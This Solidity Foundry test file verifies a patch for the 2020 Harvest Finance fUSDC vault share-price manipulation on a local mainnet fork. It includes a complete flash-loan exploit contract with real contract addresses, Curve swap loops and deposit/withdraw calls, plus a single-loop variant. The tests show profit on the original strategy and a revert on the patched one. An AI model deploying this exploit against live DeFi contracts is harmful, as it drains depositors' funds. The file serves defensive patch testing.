// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Harvest Finance (Oct 2020) fUSDC share-price manipulation.
//
// The fix (patch/fix.diff): CRVStrategyStableMainnet.investedUnderlyingBalance() values the
// strategy's yCRV at curvePriceCheckpoint (the per-yCRV price recorded by the trusted
// doHardWork()) instead of the live Curve y-pool quote calc_withdraw_one_coin. The patched
// runtime in patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2020-10-HarvestFinance_exp --match-path test/HarvestFinance_patch.sol -vv

interface IFVault {
    function deposit(uint256 amountWei) external;
    function withdraw(uint256 numberOfShares) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function underlyingBalanceWithInvestment() external view returns (uint256);
}

interface ICRVStrategy {
    function investedUnderlyingBalance() external view returns (uint256);
    function curvePriceCheckpoint() external view returns (uint256);
    function ycrvVault() external view returns (address);
    function underlyingValueFromYCrv(uint256 ycrvBalance) external view returns (uint256);
}

interface IYcrvVault {
    function balanceOf(address account) external view returns (uint256);
    function getPricePerFullShare() external view returns (uint256);
}

IUniswapV2Pair constant USDC_PAIR = IUniswapV2Pair(0xB4e16d0168e52d35CaCD2c6185b44281Ec28C9Dc);
IUniswapV2Pair constant USDT_PAIR = IUniswapV2Pair(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852);
IcurveYSwap constant CURVE_Y = IcurveYSwap(0x45F783CCE6B7FF23B2ab2D70e416cdb7D6055f51);
IFVault constant FUSDC = IFVault(0xf0358e8c3CD5Fa238a29301d0bEa3D63A17bEdBE);
ICRVStrategy constant STRATEGY = ICRVStrategy(0xD55aDA00494D96CE1029C201425249F9dFD216cc);
IUSDT constant USDT_TOKEN = IUSDT(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20 constant USDC_TOKEN = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);

/// The DeFiHackLabs attack from test/HarvestFinance_exp.sol (ContractTest.testExploit),
/// moved into its own contract so it can run against both versions. Same loans, same
/// six loops, same calls and amounts.
contract HarvestAttacker {
    uint256 usdcLoan = 50_000_000 * 10 ** 6;
    uint256 usdcRepayment = (usdcLoan * 100_301) / 100_000;
    uint256 usdtLoan = 17_300_000 * 10 ** 6;
    uint256 usdtRepayment = (usdtLoan * 100_301) / 100_000;

    function attack() external {
        USDT_TOKEN.approve(address(CURVE_Y), type(uint256).max);
        USDC_TOKEN.approve(address(CURVE_Y), type(uint256).max);
        USDC_TOKEN.approve(address(FUSDC), type(uint256).max);
        USDT_TOKEN.approve(address(USDT_PAIR), type(uint256).max);
        USDC_TOKEN.approve(address(USDC_PAIR), type(uint256).max);
        USDC_PAIR.swap(usdcLoan, 0, address(this), "0x");
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        if (msg.sender == address(USDC_PAIR)) {
            USDT_PAIR.swap(0, usdtLoan, address(this), "0x");
            USDC_TOKEN.transfer(address(USDC_PAIR), usdcRepayment);
        }
        if (msg.sender == address(USDT_PAIR)) {
            for (uint256 i = 0; i < 6; i++) {
                theSwap();
            }
            USDT_TOKEN.transfer(msg.sender, usdtRepayment);
        }
    }

    function theSwap() internal {
        CURVE_Y.exchange_underlying(2, 1, 17_200_000 * 10 ** 6, 17_000_000 * 10 ** 6);
        FUSDC.deposit(49_000_000_000_000);
        CURVE_Y.exchange_underlying(1, 2, 17_310_000 * 10 ** 6, 17_000_000 * 10 ** 6);
        FUSDC.withdraw(FUSDC.balanceOf(address(this)));
    }
}

/// One manipulation loop paid for with the attacker's own capital (no flash loan), to
/// measure what the vault itself pays out per round trip.
contract OneLoop {
    uint256 public sharesMinted;
    uint256 public usdcWithdrawn;
    uint256 public investedAtDeposit;
    uint256 public investedAtWithdraw;

    function run() external {
        USDT_TOKEN.approve(address(CURVE_Y), type(uint256).max);
        USDC_TOKEN.approve(address(CURVE_Y), type(uint256).max);
        USDC_TOKEN.approve(address(FUSDC), type(uint256).max);

        CURVE_Y.exchange_underlying(2, 1, 17_200_000 * 10 ** 6, 17_000_000 * 10 ** 6);
        investedAtDeposit = STRATEGY.investedUnderlyingBalance();
        FUSDC.deposit(49_000_000_000_000);
        sharesMinted = FUSDC.balanceOf(address(this));

        CURVE_Y.exchange_underlying(1, 2, 17_310_000 * 10 ** 6, 17_000_000 * 10 ** 6);
        investedAtWithdraw = STRATEGY.investedUnderlyingBalance();
        uint256 before = USDC_TOKEN.balanceOf(address(this));
        FUSDC.withdraw(sharesMinted);
        usdcWithdrawn = USDC_TOKEN.balanceOf(address(this)) - before;
    }
}

contract HarvestFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd55ada00494d96ce1029c201425249f9dfd216cc.hex";
    uint256 constant DEPOSIT = 49_000_000e6;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 11_129_473);
        vm.label(address(FUSDC), "fUSDC vault");
        vm.label(address(STRATEGY), "CRVStrategyStableMainnet");
        vm.label(address(CURVE_Y), "Curve y-pool");
    }

    function _applyPatch() internal {
        vm.etch(address(STRATEGY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _oneLoop() internal returns (OneLoop loop) {
        loop = new OneLoop();
        // the attacker's own capital: USDT_TOKEN for the first swap, USDC_TOKEN for the deposit and the
        // reverse swap (the first swap returns ~17.19M of the 17.31M the reverse swap needs)
        deal(address(USDT_TOKEN), address(loop), 17_200_000e6);
        deal(address(USDC_TOKEN), address(loop), DEPOSIT + 200_000e6);
        loop.run();
        emit log_named_decimal_uint("invested balance at deposit (USDC)", loop.investedAtDeposit(), 6);
        emit log_named_decimal_uint("invested balance at withdraw (USDC)", loop.investedAtWithdraw(), 6);
        emit log_named_decimal_uint("fUSDC minted for 49M USDC", loop.sharesMinted(), 6);
        emit log_named_decimal_uint("USDC withdrawn", loop.usdcWithdrawn(), 6);
    }

    /// Control: on the original strategy the flash-loan loop nets the attacker ~839k USDC_TOKEN.
    function test_vulnerable_flashLoanLoopDrainsVault() public {
        HarvestAttacker attacker = new HarvestAttacker();
        attacker.attack();
        uint256 usdcProfit = USDC_TOKEN.balanceOf(address(attacker));
        uint256 usdtProfit = USDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC", usdcProfit, 6);
        emit log_named_decimal_uint("vulnerable: attacker USDT", usdtProfit, 6);
        assertGt(usdcProfit, 800_000e6, "the original strategy lets the loop extract USDC_TOKEN");
    }

    /// Control: one loop with own capital -- the vault pays out more than was deposited.
    function test_vulnerable_oneLoopWithdrawsMoreThanDeposited() public {
        OneLoop loop = _oneLoop();
        assertLt(loop.investedAtDeposit(), loop.investedAtWithdraw(), "the Curve swaps move the valuation");
        assertGt(loop.usdcWithdrawn(), DEPOSIT + 300_000e6, "deposit-low / withdraw-high pays out");
    }

    /// The same flash-loan attack against the patched strategy: without the share-price swing
    /// the loops only lose Curve fees, the 50M USDC_TOKEN loan cannot be repaid and everything reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultUsdcBefore = USDC_TOKEN.balanceOf(address(FUSDC));
        uint256 supplyBefore = FUSDC.totalSupply();
        uint256 investedBefore = STRATEGY.investedUnderlyingBalance();

        HarvestAttacker attacker = new HarvestAttacker();
        vm.expectRevert("ERC20: transfer amount exceeds balance");
        attacker.attack();

        assertEq(USDC_TOKEN.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDC_TOKEN.balanceOf(address(FUSDC)), vaultUsdcBefore, "vault keeps its USDC_TOKEN");
        assertEq(FUSDC.totalSupply(), supplyBefore, "no shares left minted");
        assertEq(STRATEGY.investedUnderlyingBalance(), investedBefore, "strategy position untouched");
        emit log_named_decimal_uint("patched: vault idle USDC", USDC_TOKEN.balanceOf(address(FUSDC)), 6);
    }

    /// The root cause is gone: the Curve swaps no longer move the valuation, so one loop with
    /// the attacker's own capital gets back no more than it deposited.
    function test_patched_curveSwapsDoNotMoveSharePrice() public {
        _applyPatch();
        OneLoop loop = _oneLoop();
        assertEq(loop.investedAtDeposit(), loop.investedAtWithdraw(), "valuation ignores the pool state");
        assertLe(loop.usdcWithdrawn(), DEPOSIT, "no more out than in");
        assertGe(loop.usdcWithdrawn(), DEPOSIT - 1, "and the deposit comes back (rounding only)");
    }

    /// The patched valuation is the recorded per-yCRV price times the strategy's yCRV, and an
    /// honest deposit followed by a withdrawal returns the deposit.
    function test_patched_honestDepositWithdrawStillWork() public {
        _applyPatch();
        IYcrvVault ycrvVault = IYcrvVault(STRATEGY.ycrvVault());
        uint256 ycrv = ycrvVault.balanceOf(address(STRATEGY)) * ycrvVault.getPricePerFullShare() / 1e18;
        uint256 expected = ycrv * STRATEGY.curvePriceCheckpoint() / 1e18;
        assertEq(STRATEGY.investedUnderlyingBalance(), expected, "yCRV valued at the checkpoint");
        // the checkpoint is within 0.1% of the live quote for the same yCRV in an undisturbed pool
        uint256 live = STRATEGY.underlyingValueFromYCrv(ycrv);
        emit log_named_decimal_uint("invested balance, patched (USDC)", expected, 6);
        emit log_named_decimal_uint("invested balance, live quote (USDC)", live, 6);
        assertApproxEqRel(expected, live, 0.001e18);

        address alice = makeAddr("alice");
        deal(address(USDC_TOKEN), alice, 1_000_000e6);
        uint256 supply = FUSDC.totalSupply();
        uint256 value = FUSDC.underlyingBalanceWithInvestment();
        vm.startPrank(alice);
        USDC_TOKEN.approve(address(FUSDC), type(uint256).max);
        FUSDC.deposit(1_000_000e6);
        uint256 shares = FUSDC.balanceOf(alice);
        assertEq(shares, 1_000_000e6 * supply / value, "shares minted at the vault's share price");
        FUSDC.withdraw(shares);
        vm.stopPrank();
        emit log_named_decimal_uint("alice: fUSDC minted for 1M USDC", shares, 6);
        emit log_named_decimal_uint("alice: USDC after withdrawing", USDC_TOKEN.balanceOf(alice), 6);
        assertApproxEqAbs(USDC_TOKEN.balanceOf(alice), 1_000_000e6, 1, "alice gets her deposit back");
        assertEq(FUSDC.balanceOf(alice), 0);
    }
}
